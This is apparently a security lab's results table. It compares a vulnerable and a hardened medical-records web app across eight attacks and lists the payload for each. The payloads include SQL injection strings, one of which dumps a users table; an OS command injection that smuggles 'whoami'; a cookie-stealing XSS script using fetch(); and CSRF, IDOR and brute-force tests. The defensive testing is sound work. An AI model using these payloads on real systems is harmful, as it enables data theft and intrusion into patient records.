| Test | Attack | Payload | Vulnerable mode | Secure mode | Blocking layer(s) | Logged by |
|---|---|---|---|---|---|---|
| TC1 | A1 SQLi (tautology) | `' OR '1'='1' --` | EXPLOITED: listed another doctor's patients (Bob Nguyen, Dana Lee) | BLOCKED: HTTP 403, no extra rows | L1 | - |
| TC2 | A1 SQLi (UNION) | `x' UNION SELECT id, username, password, role, display_name FROM users --` | EXPLOITED: dumped users table: usernames + plaintext passwords | BLOCKED: HTTP 403, users table not returned | L1 | - |
| TC3 | A2 OS command inj. | `P001 & echo CMD_INJECTION_OK & whoami` | EXPLOITED: server ran attacker command (whoami -> root) | BLOCKED: HTTP 403, command not executed | L1 | L5 |
| TC4 | A3 Stored XSS | `<script>fetch('http://127.0.0.1:9999/steal?c='+document.cookie)</script>` | EXPLOITED: script runs in the doctor's browser | BLOCKED: note rejected, HTTP 400 | L3 | L5 |
| TC5 | A4 IDOR | `GET /records/2 as alice (owns /records/1)` | EXPLOITED: Alice read Bob's record (diagnosis visible) | BLOCKED: HTTP 403 | L3 | - |
| TC6 | Extra: CSRF | `Forged by evil.example (POST, no token)` | EXPLOITED: note saved without a CSRF token | BLOCKED: HTTP 400, note not saved | L2 | - |
| TC7 | Extra: brute force | `8 wrong passwords for dr_tran` | EXPLOITED: 8 password guesses accepted with no throttling | BLOCKED: locked out after 5 failed guesses (HTTP 429) | L1 | L5 |
| TC8 | A1 SQLi (WAF bypass) | `x' OR name LIKE '%` | EXPLOITED: listed another doctor's patients despite the WAF | BLOCKED: HTTP 400, no extra rows | L3 | L5 |

Median latency of a normal search request (40 requests): vulnerable 2.9 ms, secure 4.7 ms, overhead +1.8 ms.
